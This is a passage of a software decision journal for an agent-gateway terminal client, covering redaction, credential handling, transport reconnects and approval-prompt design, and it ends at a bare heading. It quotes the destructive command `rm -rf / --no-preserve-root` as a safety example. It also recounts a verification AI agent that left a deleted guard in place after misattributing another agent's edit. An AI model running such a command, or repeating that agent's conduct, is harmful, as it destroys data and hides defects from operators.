**Rationale.** Prettier is here on a lease. It arrived with the TypeScript bootstrap and leaves with it (ADR-0004), so scoping it to the tree it was chosen for is the load-bearing argument: a formatter for a superseded language should not be the authority on Python-era documentation it was never configured to understand. The `check` job's `prettier --check .` step had been failing on `main` since `064967b` — not on TypeScript, which typechecks clean and passes all 45 vitest tests, but on ten markdown and JSON files under `docs/`.

A second, narrower reason applies to exactly one of those ten files. `docs/plans/2026-08-02-talaria-v0-1-prototype-plan.md` is byte-pinned by the doc-review artifact's `target_sha256_after: 010ff5f6…`; running `prettier --write` would rewrite it and invalidate the hash that proves the review gate was satisfied. That is a real hazard, but it is one file, not a general property of `docs/` — the other pinned target on record, the requirements brainstorm, formats clean and was never in the failing set. The scoping decision would stand on the tool-lifecycle argument alone.

**Rejected alternatives.** `prettier --write .` (invalidates the pinned plan hash described above, and would keep doing so every time that plan is regenerated). Deleting the `check` job (it still carries real signal — typecheck plus 45 tests — until `src/` is removed). Per-file ignore entries (every new document under `docs/` would fail CI until someone remembered to add it, which is how this failure accumulated in the first place).

**Revisit when.** The superseded `src/` tree is removed, at which point Prettier and the entire `check` job leave the repository with it. Also revisit if documentation formatting ever needs to be mechanically enforced — that would call for a markdown-aware linter chosen for the Python era, configured to leave pinned artifacts alone.

## 2026-08-02 — The domain view model is an immutable snapshot plus a set of change markers

**Author.** v0.1 unit U3

**Decision.** Every projection emission is a frozen dataclass (`talaria.domain.projection.Snapshot`) carrying the transcript view, the sub-agent view, the prompt view, and the KTD5 status payload, plus `changed: frozenset[str]` naming which of those four regions differs from the previous emission. The UI skips untouched regions without the domain knowing what a widget is.

**Why U3 decided this and not U5.** ADR-0002 left the view-model shape open and assigned it to "the first vertical slice's re-render-cost evidence", which the plan pointed at U5. But U3 has to ship `projection.py`, the status payload, the terminal-read views, and the UI view models *before* U5 exists, so as ordered the question could not be answered where it was asked. U3 chooses; U5 measures and records the number.

**Rationale.** AE2 requires that replaying one corpus twice produces an identical projection. Comparing two values is trivial; comparing two mutation histories is not. In-place mutation would have made the determinism requirement awkward to test at exactly the point where it matters most.

**Rejected alternatives.** In-place mutation with dirty flags (cheaper per frame, but AE2's comparison becomes a bespoke differ nobody trusts). Emitting a diff instead of a snapshot (smaller payloads, but the UI then has to reconstruct state, which puts a second copy of the domain in the presentation layer — the thing ADR-0002 exists to prevent).

**Cost.** One allocation per emission. That is precisely what U5 is asked to measure against KTD14's thresholds; if the measurement is bad, the ADR records it with the evidence rather than U3 having guessed silently.

**Revisit when.** U5's gate publishes its re-render cost and memory growth curve.

## 2026-08-02 — Cancelled is a sticky turn state, and sub-agent rows outlive their turn

**Author.** v0.1 unit U3, from the reconciliation-catalogue read

**Decision.** Two deliberate divergences from Hermes, both recorded in the catalogue with named tests.

`turn == "cancelled"` survives until the next `message.start`. Hermes's `interrupted` latch does the same thing internally (`ui-tui/src/app/turnController.ts:989` is the only site that clears it), but it settles the *displayed* status to `ready` immediately. R4 requires the transcript to show that a turn was cancelled rather than that it ended, and KTD5's status enum already has a `cancelled` member — so a status payload sampled after a cancelled turn reports `cancelled`, not `idle`.

Sub-agent rows are cleared by the next `message.start` rather than at turn end. Hermes drops them at `idle()` and archives the fan-out to disk via `spawn_tree.save`. Talaria has no archive to move them into, because R17 forbids authoring sub-agent state and `spawn_tree.save` is the concrete method that rule excludes.

**Rationale.** The second decision is what makes AE14 testable rather than vacuous. AE14 asks that a terminal sub-agent row survive a late progress event; if rows vanish at turn end, the late event has no row to fail to overwrite and the guard is never exercised.

**Rejected alternatives.** Clearing rows at turn end and testing the guard only mid-turn (matches Hermes, but leaves the AE14 sequence untested where it actually occurs — after `message.complete`). Building a Talaria-side spawn archive (violates R17, and R17 exists because a read-only client is the whole standalone-client boundary in ADR-0001).

**Cost.** One turn's fan-out is retained after the turn ends. Queued at P2 alongside the reasoning-buffer decision, with the U5 growth curve as the input.

**Revisit when.** U5's memory growth curve makes domain-side eviction a requirement, or a live session shows a fan-out large enough for the one-turn retention to matter.

## 2026-08-03 — Textual passed its gate; the presentation layer is settled and ADR-0005 is accepted

**Author.** v0.1 unit U5 — the replay-driven Textual shell and framework validation gate

**Decision.** Textual 8.2.8 is Talaria's presentation layer for v0.1, recorded as [ADR-0005](../../platform-specs/04-architecture/adrs/0005-textual-is-talarias-presentation-layer.md), `accepted` by the operator on 2026-08-03. The gate ran three times that day — `pass` on a gate that was measuring itself, `fail` on the repaired gate, and `pass` on the repaired gate once the three defects it found were fixed. Acceptance rests on the third run and its thirteen checks; measurements and the full sequence are in [Textual validation gate results](../analysis/2026-08-03-textual-validation-gate-results.md).

**The gate is a shipped command, not a one-off script.** `uv run talaria gate --corpus <recording> --deltas 50000` replays both corpora through the real `TalariaApp`, compares every measurement against KTD14's thresholds, prints the whole record as JSON, and exits non-zero on a fail verdict. Re-establishing the verdict after a Textual upgrade is therefore one command rather than an archaeology exercise.

**Rationale.** The plan's central bet was that the prototype and the gate are the same build, because a gate that measures a purpose-built harness proves the harness. That held: every number came from the app the operator runs.

**Two passes, not one, and the reason is a correction.** The first version of the gate measured only an unbounded replay, and reported 1 render tick — because the domain reducer drains 53,516 frames in 2.3 seconds, long before a 50ms coalescing tick can fire more than a handful of times. That is a real result about the reducer and a meaningless one about the renderer, and reporting it alone would have claimed a renderer verdict on reducer evidence. The gate now also replays on the corpus's recorded cadence, scaled to a 60-second window, where the render loop runs 2,907 times against a live stream.

**Answers to two questions earlier ADRs deferred.** ADR-0002 asked for the re-render cost of U3's immutable-snapshot view model: it is not the bottleneck, because one snapshot is allocated per flush rather than per frame. ADR-0004 warned that transcript virtualization would have to be owned explicitly: true, and it cost about 120 lines, holding 501 mounted widgets across a corpus that produced 4,454 lines. It also turned out to be where all three gate failures lived, which is the honest version of "cheap".

**Rejected alternatives.** Switching to `prompt_toolkit` anyway (trades a measured framework for an assessed one). Deferring the framework decision further (the deferral existed to buy evidence; the evidence exists).

**Cost.** A `textual>=8.2.8,<9` pin, and a namespace shared with a large private framework surface — see the LEARNINGS entry on `_closing`.

**Revisit when.** The Textual pin is widened, a real terminal host exercises what the headless gate could not, or the recorded steady-state memory slope of 0.23 MB per 1,000 frames starts to matter in a real session. That slope rose from 0.11 when the reconciliation defect was fixed, because the pane now does work it had been skipping — see the LEARNINGS entry on defects that suppress the cost of the work they suppress.

## 2026-08-03 — The projection publishes its committed boundary; a bounded window tracks a position, not a tally

**Author.** v0.1 milestone-1, closing the U5 gate failure

**Decision.** Two rules for any renderer that diffs against `TranscriptView`.

1. **The domain names the settled region; the renderer never infers it.** `TranscriptView.committed_lines` is the index where the provisional streaming block begins. A renderer may skip re-examining lines below it and must re-examine everything above it, every tick. Inferring "settled" from two snapshots agreeing on a line is invalid, because the provisional block sits *after* the committed lines and moves down whenever an entry commits mid-stream.
2. **A bounded window stores where it starts, not how much it has evicted.** `TranscriptPane._top` is an absolute index. `condensed_count` is derived from it, so mounted-plus-condensed equals the transcript length by construction, and the number can fall when the window is re-derived further up.

**Rejected alternatives.** *Reconciling the full window each tick* — correct, and O(transcript) per 50ms tick, which is the cost KTD14 exists to bound. *Making notice lines non-transient* — proposed in the defect report and does nothing, because the notice lines were never transient; the streaming block is what moves. *Placing the provisional block before the committed lines* so the projection is append-only — contradicts KTD10, which requires a mid-stream `read_terminal` to describe the screen the operator is actually looking at.

**Rationale.** The renderer cannot compute the boundary from the data it receives, and every attempt to guess it is a guess about immutability — exactly the class of assumption that should be stated by the party that owns it. The cost is one integer per snapshot. Adding it to a frozen dataclass in the domain does not import a framework, so ADR-0002 is untouched.

**Cost.** `TranscriptView` gains a field that every hand-built view in a test must now either pass or default. The default is `0` — "assume nothing is settled" — so omitting it makes a consumer do more work rather than skip work it should have done.

**Revisit when.** The transcript grows a second provisional region (an editable draft in the scroll-back, say). Then one integer stops being enough and the projection should publish spans rather than a boundary.

## 2026-08-03 — The gate's corpora are cited by digest, and the stress corpus is generated rather than committed

**Author.** v0.1 unit U5

**Decision.** Neither gate corpus enters version control (R29). The recorded session is cited by opaque label, sha256 and frame count. The 53,516-frame stress corpus is *generated* from a seed by `talaria.replay.stress.build_stress_corpus`, and the results doc records the seed and the digest rather than shipping the file.

**Rationale.** A checked-in corpus is a provenance claim nothing verifies — it is whatever was committed, and a later edit is invisible. A seed plus a digest is checkable in one command: regenerate, compare. It is also the only form of provenance compatible with a public repository whose corpora may carry session content the redaction deny-set missed.

**Why the stress corpus is synthetic at all.** The recorded session proves the interface handles *actual* traffic (R30). It cannot carry the thresholds, because its size is whatever the session happened to be, and a threshold measured against an accidental number is not a threshold. The two corpora answer different questions and the results doc keeps them separate.

**Rejected alternatives.** Committing a small real corpus (R29 forbids it, and small defeats the purpose). Generating without a seed (reproducibility is the whole claim). Citing a local path (the public-context rule forbids it, and a path is not evidence anyway).

**Cost.** Anyone reproducing the gate must either supply their own recording or accept that the recorded-session half is skipped. The command degrades honestly: without `--corpus` it runs the stress passes and omits the recorded-session checks rather than pretending.

**Revisit when.** A corpus is needed by a consumer that cannot run the generator — for example a cross-language comparison that has no Python.

## 2026-08-03

### Redact URL credentials by position, and do not redact URL paths at all

**Author.** v0.1 milestone-1 integration, after external review of the redaction boundary

**Decision.** The recorder withholds credentials from the two URL positions that are *defined* to hold them — userinfo and named query parameters — and withholds nothing from a URL's path, even when the path is known to carry a bearer capability.

**Rejected alternatives.** A Hermes-shaped rule for `/devtools/browser/<segment>` was rejected as worse than doing nothing: it protects exactly one known shape while creating the appearance that paths are handled, so the next capability-bearing path leaks silently against a reader's belief that it cannot. That is the identical staleness failure the method deny-set was already bitten by, and the reason the key-name net exists behind it. A "high-entropy path segment" heuristic was rejected because it redacts the commit SHAs, content hashes and UUID resource ids the corpus exists to study — over-redaction is a different failure, not the safe direction, which is the same principle that keeps the sixteen non-credential `token` key names out of the net.

**Rationale.** Userinfo and query parameters have credential semantics independent of any application: `user:password@host` is a credential by RFC, and a query key named `token` or `ticket` is one by the gateway's own protocol. A path segment has no such semantics — it is a capability only because some specific service decided it was, which means any rule covering it is a bet on one service's URL shape. Redaction rules that encode a bet age badly and hide their own staleness.

**Cost, stated plainly.** A capability-bearing path is recorded verbatim. This is *not* mitigated by loopback: loopback is the default CDP host, not a constraint, and Hermes documents `BROWSER_CDP_URL` to operators as accepting any Chromium-family browser, so remote CDP is an ordinary configuration today. The residual exposure needs an operator who has configured a remote endpoint *and* a corpus that leaves the machine.

**The candidate fix, and what blocks it.** Withholding the path of non-loopback `ws`/`wss` URLs carries no service-specific shape and costs nothing on study data, since SHAs and resource ids live in `http`/`https` document URLs. It is blocked on *sequencing*, not on harness cost: the comparator would have to encode an expectation about a redactor rule the remote-attach work has not yet defined. The comparator change itself is around ten lines mirroring the existing query-key allowance — an earlier version of this entry priced it as a change to the parity relation, which overstated it and would have caused whoever picked it up to defer it again.

**Revisit when.** Remote gateway attach is implemented (the natural place to extend the comparator), or a non-loopback host is observed in a recorded URL. Both triggers and the mechanical check are in `QUEUED.md`. The trigger this entry originally carried — "remote CDP becomes supported" — was wrong: it had already happened, so it could never fire.

## 2026-08-03

### Tests over real subprocesses assert invariants, not schedules

**Author.** v0.1 milestone-1 integration, from external review; written before segment 3 rather than after its first flake

**Decision.** A test that spawns a real process, or shares a resource with a background loop, asserts a load-independent invariant. Where it needs a specific outcome, it *drives* the precondition rather than hoping the scheduler supplies it.

**The evidence this is a family, not an incident.** Three in this suite already, all with the same mechanism — an unstated timing assumption that holds on an idle machine and dissolves under CI load, where the window is usually exactly the cost of a process spawn:

- `test_the_status_command_runs_and_renders_under_replay` asserted `outcome == "ok"` on a tick fired while the app's own status loop (`talaria/ui/app.py:154`, which ticks before its first sleep) still had one in flight. The KTD5 guard correctly returned `overlapped_skip`. The guard was working; the test assumed it was the only caller.
- An overlap test configured a 0.3s timeout against a child that slept 0.2s, leaving 0.1s for a Python interpreter to start.
- `test_overlap_at_most_one_child_ever` reported zero successful invocations of three on a CI leg. Still unexplained, deliberately not folded into the first item's fix — a fix that explains one member of a family and absorbs the other closes an open defect on a resemblance.

**The two rules.**

1. *Assert the invariant, not the schedule.* "At most one child ever ran" is load-independent. "This particular attempt returned `ok`" is a bet on scheduling. Both were available in the status case and only one of them is a test.
2. *A test sharing a resource with a background loop must stop the loop or account for it.* Accounting can be a bounded retry, but the comment must say which background actor it is racing, or the next reader will read the retry as superstition.

**Rejected alternative.** Reruns, retry plugins, or marking the tests flaky. That treats an unstated precondition as noise, and it hides exactly the class of defect where the production code has a real race — the reason the still-unexplained third instance is kept open rather than retried away.

**Why now.** Segment 3 (U7 transport, U8 remote attach, U10 acceptance against a launched gateway) adds a live socket, reconnect timers, and PTY-driven credential prompts: the highest concentration of background actors and real process spawns in the plan. The cost of this convention is a comment and a driven precondition; the cost of discovering it there is a CI flake that reads as a transport bug.

**Revisit when.** A fourth instance appears despite the rule, which would mean the rule is being read as advice rather than as a precondition to state, or a test genuinely needs to assert a timing property — in which case it should measure a distribution, not a single attempt.

## 2026-08-03

### The credential is a per-dial provider, and the correlation key carries a connection epoch

**Author.** v0.1 milestone-2, unit U7 (live transport)

**Decision.** Two shapes in the live transport are fixed here, and neither is negotiable by a later unit without a new entry.

1. **Credentials are acquired through `CredentialProvider.acquire()`, called on every dial including every reconnect.** v0.1 ships `LoopbackTokenProvider` only. The environment and the credential file are re-read per call, so a rotated token is picked up by the next reconnect; a credential that came from the interactive prompt is held in memory and never re-prompted.
2. **In-flight RPCs are keyed by `(connection epoch, request id)`, and request ids restart at 1 on every epoch.** A reply read from a connection that is no longer current is counted and discarded. Every call interrupted by a disconnect resolves to `unknown` — never to an error and never to a success.

**Rejected alternatives.** Fetching a token once at startup is correct for the loopback `?token=` form and only for it, and it makes the reconnect path silently depend on the credential being a fixed string — adding gated `?ticket=` support later would then mean rewriting reconnect, which is the most concurrency-sensitive code in the client. Keying replies by request id alone is correct until a reconnect races a late reply, at which point it converts an honest `unknown` into a reported success; that is the one failure R35 names explicitly. A globally monotonic id counter would make the epoch key look correct while making its guard permanently unreachable (see LEARNINGS).

**Rationale.** Both decisions cost one small object each and buy the property that the *shape* of the code does not change when the deferred work lands. The provider is one interface and one class; the epoch is one integer and a tuple key.

**Cost, stated plainly.** Two counters and a per-dial round trip that, for the loopback provider, reads one environment variable and possibly stats one file. Nothing measurable.

**Revisit when.** Remote or gated attach lands (`GatedTicketProvider` is specified in QUEUED.md), or the client ever needs more than one connection open at a time — at which point "the current epoch" stops being a single value and the discard rule needs restating.

### The transport publishes connection state by callback, and `connect_failed` is a cause, not a state

**Author.** v0.1 milestone-2, unit U7 (live transport)

**Decision.** `LiveSource` reports connection lifecycle through an `on_connection(state, detail)` callback rather than by injecting synthetic frames into the frame stream. R35's four conditions map onto KTD5's five frozen states as: authentication failure → `auth_failed`; initial connection failure → `disconnected` with `failure_kind == "connect_failed"` and no epoch ever opened; disconnect → `disconnected` after an epoch was opened; reconnect → `reconnecting`. The cause travels beside the state as a `detail` string. `auth_failed` survives `close()`.

**Rejected alternatives.** Emitting a synthetic `gateway.disconnected` event would carry the state into domain state through the existing reducer with no new plumbing — and would put a frame in the recorded corpus that no gateway ever sent, poisoning the one artifact whose entire value is that it is a faithful record. Adding a sixth `connect_failed` member to `ConnectionStatus` would be a `version: 2` change to the status contract KTD5 froze at the first commit, for a distinction that an accompanying string carries adequately.

**Rationale.** The seam between transport and domain is narrow on purpose (KTD3); a second channel for a second kind of information is cheaper than widening the first one, and it keeps "what arrived on the wire" and "what the transport is doing" separable in the corpus.

**Cost, stated plainly.** The transport re-declares `LiveConnectionState` rather than importing `ConnectionStatus` (ADR-0002 keeps the domain out of the transport's imports), so two spellings of one enum exist. `tests/transport/test_reconnect.py::test_the_transport_and_domain_connection_enums_are_identical` is the price, paid once.

**Revisit when.** A third consumer needs transport state and the callback starts growing parameters, or the status contract moves to `version: 2` for an unrelated reason — the natural moment to fold `connect_failed` in properly.

### The credential file is TOML, and looser-than-0600 is refused before it is read

**Author.** v0.1 milestone-2, unit U7 (live transport)

**Decision.** `<config_dir>/credentials` is a TOML document with a `token` key and an optional `url` key. Any file whose mode has a group or other bit set is refused with an error naming the mode and the `chmod` that fixes it; the check runs before the file is opened. Owner-execute (`0700`) is not refused — it exposes the file to nobody the way `0640` does.

**Rejected alternatives.** A bare single-line token file is what an operator would produce with `echo`, and it is genuinely more convenient — but it cannot carry the endpoint, and supporting both formats means guessing which one a file is, which is exactly the ambiguity a credential path should not have. Reading the file first and checking permissions afterwards produces a friendlier error and defeats the check: a file the whole machine can read has already leaked, and opening it anyway is the one action that makes the leak useful.

**Rationale.** KTD15 already establishes TOML as this repository's configuration language and `talaria/config.py` as the only reader of `config.toml`; using a second format for the file next to it would be a decision with no argument behind it. Whitespace is stripped from the value because `echo "$TOKEN"` appends a newline, and the gateway's constant-time comparison rejects it with no useful message.

**Cost, stated plainly.** An operator who writes the file by hand must type `token = "..."` rather than the bare value, and the error for a malformed file says so explicitly.

**Revisit when.** A second credential form needs storing (a refresh token for the deferred RFC 8252 native-app flow), which the TOML shape already accommodates — or an OS keychain becomes the primary store, at which point this file becomes a fallback and its format matters less.

### An agent that deliberately breaks code works in a disposable clone, never in the shared checkout

**Author.** v0.1 milestone-2, unit U7 (live transport) — raised by the milestone-1 review agent after a misattribution

**Decision.** Any agent whose method is deliberate breakage — mutation testing, "prove this test can fail", injected-failure verification — extracts its own copy with `git archive <ref> | tar -x -C <scratch>` and works there. It does not mutate files in the operator's working tree, even transiently, and it does not create scratch test files under `tests/`. **The rule is carried in the agent's prompt, not only here.** A subagent never reads this file; its entire world is the text it was spawned with, so a standard recorded only in the journal reaches the humans and the parent and no one who has to follow it. Treat the prompt as a configuration surface: anything an agent must do belongs in the prompt text verbatim, and the omission recurs once per agent that is not told.

**Rejected alternatives.** Coordinating between adversaries with a snapshot protocol — announce, mutate, restore, announce — does not work, because **snapshot-and-restore is only sound for a single writer.** Agent A snapshots, Agent B mutates the same file, A restores from its snapshot and writes back a baseline that already contains B's edit — or erases it. Both agents `diff` against their own snapshot, both report a clean restore, and the file is still wrong. That is not a hypothetical; it is the state this incident produced. Serializing adversarial agents so only one mutates at a time is sound, but it buys correctness by deleting the parallelism the verification panel exists for. Doing nothing and relying on each agent to restore what it broke is what we did; it held for each agent's own mutations and did not survive a second writer.

**Rationale.** Two U7 verification agents mutated `talaria/transport/rpc.py` concurrently. One saw the other's breakage, assumed a closed world of itself plus the one agent it knew about, attributed the damage to the milestone-1 reviewer, and deliberately left the file broken so as not to disturb what it believed was that agent's in-flight experiment. The reviewer had never written to the tree at all and proved it: `rpc.py` does not exist on the branch it reviewed. So a real defect — the epoch guard deleted from the one function whose job is to never confirm an unconfirmed call — sat in the checkout preserved by an act of care aimed at the wrong thing. A guard protecting a false premise reads as diligence and costs more than no guard, because the next reader trusts it.

Two things generalize past the incident. First, **an agent's model of "who else is writing here" is whatever its prompt happened to mention, which is almost never the real set** — the reporting agent knew about neither the peer it blamed nor its own sibling. That is why the fix cannot be a coordination protocol between agents: they cannot enumerate each other. Second, **the danger is worst for exactly the files an adversary is most likely to be pointed at.** `rpc.py` was untracked, so there was no committed baseline and no `git restore`; the only recovery path was one agent's private scratch backup. This inverts the usual intuition — the safest file to break in a shared tree is a committed one, and the most dangerous is the in-progress uncommitted file the implementer is still writing, which is precisely the file under review. A disposable copy is not tidiness there; it is the only thing standing between an experiment and work git cannot recover.

**Cost, stated plainly.** About 200-500ms and a working tree's worth of disk per agent, and the agent's findings cite paths inside its clone, so line numbers must be translated back before they are actionable. Both are cheap against one contaminated verification round.

**Revisit when.** Verification agents stop mutating code to prove their point, or the harness gains first-class per-agent worktrees that make the extraction implicit rather than something each prompt has to ask for.

## 2026-08-03

### A prompt is cleared before its answer is sent, and only a *known-unsent* answer puts it back

**Author.** v0.1 milestone-2, unit U8 (blocking prompts)

**Decision.** `TalariaApp.respond_live` removes the prompt from the registry *before* the respond call goes out. If the call resolves to `not_sent` — the one outcome that is definite that nothing reached any socket — `restore_prompt` puts the control back. Every other unconfirmed outcome leaves it cleared and writes a marked transcript line.

**Rejected alternatives.** *Clearing only on a confirmed reply* leaves the control live for the whole call, so a second press sends a second answer to one blocking question — and for the two bridges where the answer is a credential, the second answer is a second password attempt the operator did not intend. *Restoring on any unconfirmed outcome* is the same failure reached more slowly: `connection_lost` and `no_reply` both mean the request went out and the answer did not come back, so the gateway may well have taken the first value, and re-offering invites a second. The distinction is not new here — it is the same three-valued reasoning U7 recorded for `submit_live`, and the two now share `delivery_of` and `DELIVERY_NOTES` rather than each deciding for itself.

**Rationale.** The registry is the only place that knows which request ids are live, so it is the only place the "at most one answer" property can be enforced. Clearing first makes the property structural rather than a matter of how fast the operator's second keypress arrives.

**Cost, stated plainly.** An answer whose call fails in any way other than "never sent" is a question the operator can no longer answer. The gateway's own bridge expires after 30 seconds and the tool returns empty (`tui_gateway/server.py:2958-2998`), so the turn recovers; what is lost is the operator's chance to try again inside that window. The transcript says so explicitly rather than leaving a control that silently does nothing.

**Revisit when.** A bridge appears whose respond is idempotent by construction — a resend of the same value being provably harmless would remove the argument for clearing first — or the gateway starts acknowledging a respond with the request id it resolved, which would let a retry be correlated instead of guessed at.

### A respond value reaches the transcript only if the gateway itself offered it

**Author.** v0.1 milestone-2, unit U8 (blocking prompts)

**Decision.** One rule covers all five bridges: an answer is written into the transcript only when it is a member of the `choices` list the gateway sent (`echoable_answer` in `talaria/ui/prompts.py`). Everything else — a sudo password, a secret, free-typed clarify text — produces a value-free marker saying the bridge was answered. A *confirmed* terminal-read writes nothing at all; unconfirmed ones still write, because those are things the operator has to be told.

**Rejected alternatives.** *Echoing clarify answers* is the obviously friendlier choice and it is why the recorder's deny-set carries `clarify.respond` → `params.answer` in the first place: the key name looks innocuous and "paste the token here" is an ordinary thing for an agent to ask. *Writing nothing for any bridge* is safe and destroys the audit trail that matters most — "did I allow that command" is the question an operator asks afterwards, and only the approval choice answers it. Keying the rule on *kind* rather than on the offered list would need five decisions where one suffices, and would get the multiple-choice clarify wrong in whichever direction it was written.

**Rationale.** A gateway-offered choice is closed, machine-authored, and cannot carry operator input; anything else can. That is the whole distinction, and stating it as one rule means a bridge added later inherits the safe side by default. The transcript is also a less obvious egress than the frame log: the terminal-read bridge serves it straight back to the agent, so a credential written into it leaves the machine through a door nobody was watching.

**Cost, stated plainly.** An operator who answers a clarify sees "clarify answered" rather than what they said. The agent has the answer and normally refers to it in its next message, so the conversation stays readable; the transcript is not a keystroke log.

**Revisit when.** A bridge appears whose free-text answer is provably non-sensitive, or the transcript gains a redaction layer of its own — at which point echoing becomes a rendering decision rather than an egress one.

### An approval with no offered choices offers deny, and nothing else

**Author.** v0.1 milestone-2, unit U8 (blocking prompts)

**Decision.** When `approval.request` arrives with no `choices`, the control offers exactly `("deny",)`.

**Rejected alternatives.** *Synthesizing the usual list* (`once`/`session`/`always`/`deny`) matches what the gateway fills in most of the time and is the client granting permission the gateway never offered — the one direction where guessing wrong approves something. *Rendering no control at all* leaves a blocking prompt with no way to answer it, which is the abandoned-overlay bug Hermes already fixed once for clarify (`flushAbandonedClarify`).

**Rationale.** The gateway fills `choices` only when `allow_permanent` is present in the payload (`tui_gateway/server.py:1663-1670`), so an approval carrying neither is reachable rather than hypothetical. Deny is the only option that is safe to offer unasked, and the shipping terminal UI already treats it that way — it sends `{choice: 'deny'}` on escape without the gateway having offered anything (`ui-tui/src/app/useInputHandlers.ts:182`).

**Cost, stated plainly.** An operator who wanted to allow such a command cannot, and must let the approval expire and re-run the action. Rare, and the failure is in the direction that does not execute anything.

**Revisit when.** The gateway starts guaranteeing a `choices` list on every `approval.request`, which would make the fallback dead code and worth deleting rather than widening.

### The prompt registry stores the session, so R9's correlation clause is enforced rather than implied

**Author.** v0.1 milestone-2, unit U8 (blocking prompts)

**Decision.** `PendingPrompt` carries `session_id`, and `respond_to_prompt` refuses when the caller's session does not match it. Passing `None` skips the check, which is what a caller with no session context genuinely means.

**Rejected alternatives.** *Relying on the reducer's cross-session filter* is most of the guarantee already — an event for an unfocused session never registers a prompt — but it covers registration, not answering, and a control that outlived a focus change is precisely the case R9 names. *Checking in the app* would make it one caller's discipline; the registry is the one place that knows what session each live id belongs to, which is the same argument that put the id check there.

**Rationale.** Cost is one field and one comparison. Without it the property holds by an ordering coincidence — `focus_session` happens to clear the prompt list — and a coincidence is not something a later change can be checked against.

**Cost, stated plainly.** One more field on a frozen dataclass, and a keyword argument on a function the domain suite calls without it.

**Revisit when.** v0.1's single-session assumption ends. A real session switcher makes "the focused session" a poorer key than "the session this control belongs to", and the check becomes the primary routing rule rather than a guard.

### A new prompt takes the caret only when the composer is empty

**Author.** v0.1 milestone-2, unit U8 (blocking prompts)

**Decision.** `PromptRegion.apply` focuses a newly mounted control only when the app says the composer holds no text; otherwise the activity line does the asking.

**Rejected alternatives.** *Always focusing* is what an overlay does and it drops the keystrokes already in flight when a prompt arrives mid-word. *Never focusing* makes the common case — an idle operator, a blocking question — cost an extra keystroke to reach the only control that matters.

**Rationale.** A blocking prompt has a real claim on attention, and the composer holding text is the one observable signal that the operator is mid-thought. R8 is satisfied either way by the activity line, so focus is free to optimise for the ordinary case.

**Cost, stated plainly.** The rule depends on composer contents, so an operator who leaves stale text in the composer never gets automatic focus. Visible and self-inflicted.

**Revisit when.** The composer gains draft persistence, at which point "holds text" stops meaning "is being typed into" and the signal needs replacing with a real recent-keystroke test.

### The approval card renders the command, wrapped and visibly capped, and the transcript keeps it unclipped

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), closing an adversarial review's safety finding

**Decision.** `command` is a field on `PendingPrompt` and `PromptRow` in its own right, never folded into `summary`. The card renders it as a wrapped body between the header and the choice buttons: hard-wrapped by cell to the panel's `content_size.width`, capped at `COMMAND_PREVIEW_LINES` rows, with anything beyond replaced by a counted marker (`… +N more lines`). Newlines in the command are honoured before the wrap. The prompt's arrival transcript entry carries the whole command on its own line, unclipped; the answered entry names the choice **and** the command, bounded by the ordinary system-line clip.

**Rejected alternatives.** *Keep `description or command` as one summary line* — the shipped behaviour, and the defect: at Hermes `7f4d15515` the gateway populates `description` with the joined pattern warnings (`tools/approval.py:3616`) and sends the command in a separate field (`:3651-3660`), so the operator read "recursive delete outside the workspace" above four buttons and never saw `rm -rf / --no-preserve-root`. *Truncate with an ellipsis and no count* — a clipped row is indistinguishable from a row that ended, and the clause that makes a command dangerous is usually at the end. *Word-wrap* — whitespace is syntax in a shell command, and a wrap free to move it can make two tokens read as one. *Soft-wrap and let the container clip* — the card would be honest and its container would not, which is the same failure one level up. *Put the command only in the transcript* — the transcript scrolls; the decision does not.

**Rationale.** The shipping terminal UI reaches the same conclusion with the reason in a comment: "the full command must be reviewable before approving" (`ui-tui/src/components/prompts.tsx:97-99`), with its own `… +N more lines` marker. The audit half is the other side of the same argument — an approval that cannot be reconstructed afterwards is only half the problem solved, and "did I allow that" is not answered by a choice alone.

**Cost, stated plainly.** An approval card is now up to eleven rows instead of four, which it takes from the transcript, and `PromptRegion` becomes a `VerticalScroll` so two queued approvals stay reachable. `CommandPanel` re-wraps on `Resize`, so the rows are a function of terminal width and a test that asserts them must name a size.

**Revisit when.** The gateway starts sending a structured command (argv rather than a string), which would allow per-argument rendering; or a terminal-height budget makes a fixed six-row preview the wrong shape and it should scale with the space available.

### `outstanding_approvals` means the gateway's queue, and deny-all separates what it takes from what it counts

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), closing an adversarial review's safety finding

**Decision.** `SessionState.outstanding_approvals` searches `prompts` **and** `answering`, ordered by frame `seq`. Both consumers of the sole-outstanding-approval rule — the refusal in `respond_to_prompt` and the unanswerable marking in `prompt_view` — read it unchanged and therefore agree. `respond_to_all_approvals` returns a `DenyAllScope` with two members: `taken`, the approvals this call moved out of the registry and may restore or settle, and `already_in_flight`, the approvals another call owns. `scope.total` is what the operator is told.

**Rejected alternatives.** *Leave `outstanding_approvals` reading `prompts` and give each consumer its own predicate* — three copies of one safety rule, and the reason there were two consumers in the first place was to keep the card and the registry from disagreeing. *Merge by concatenating the two tuples* — `answering` holds what was answered most recently, which is routinely older than what is still on screen, and the order is a claim about which command an answer would reach. *Have deny-all take the in-flight approvals too* — two owners for one prompt means either a double settle or a control resurrected while its own answer is travelling. *Report `len(taken)`* — the gateway's `all: true` resolves every queue entry, so the count would understate a safety action by exactly the approvals the operator can least afford to lose track of. *Refuse deny-all while any answer is in flight* — leaves the operator with no action at all for the length of a round trip, in the state the rule exists to get them out of.

**Rationale.** "Outstanding" is a statement about the peer's queue, not about the client's screen. `respond_to_prompt` empties `prompts` before the call goes out, so a client-side container is empty for exactly as long as the peer is still holding the entry — which is the whole window the rule has to cover. Reading the screen made the approval the operator had *just answered* invisible to the rule that exists to stop a second one being answered, and `_spawn_live` runs each respond as its own task, so that window is one the operator is looking at a live interface in.

**Cost, stated plainly.** `outstanding_approvals` now sorts, so it is O(n log n) on a set that is one or two entries in practice. Deny-all's return type is a small dataclass instead of a tuple, which every caller must destructure knowingly.

**Residual risk, stated rather than papered over.** With one answer in flight and deny-all pressed, two `approval.respond` calls are legitimately on the wire, and which the gateway applies first is its own FIFO's business. The count is honest about what the `all` reached; nothing client-side can make the interleaving deterministic. This is the same residual the missing request id causes and it closes the same way.

**Revisit when.** `approval.request` carries a correlating identifier, which retires the sole-outstanding rule and both of its consumers.

### One function decides what an answered prompt may claim, and both answer paths go through it

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), closing an adversarial review's honesty finding

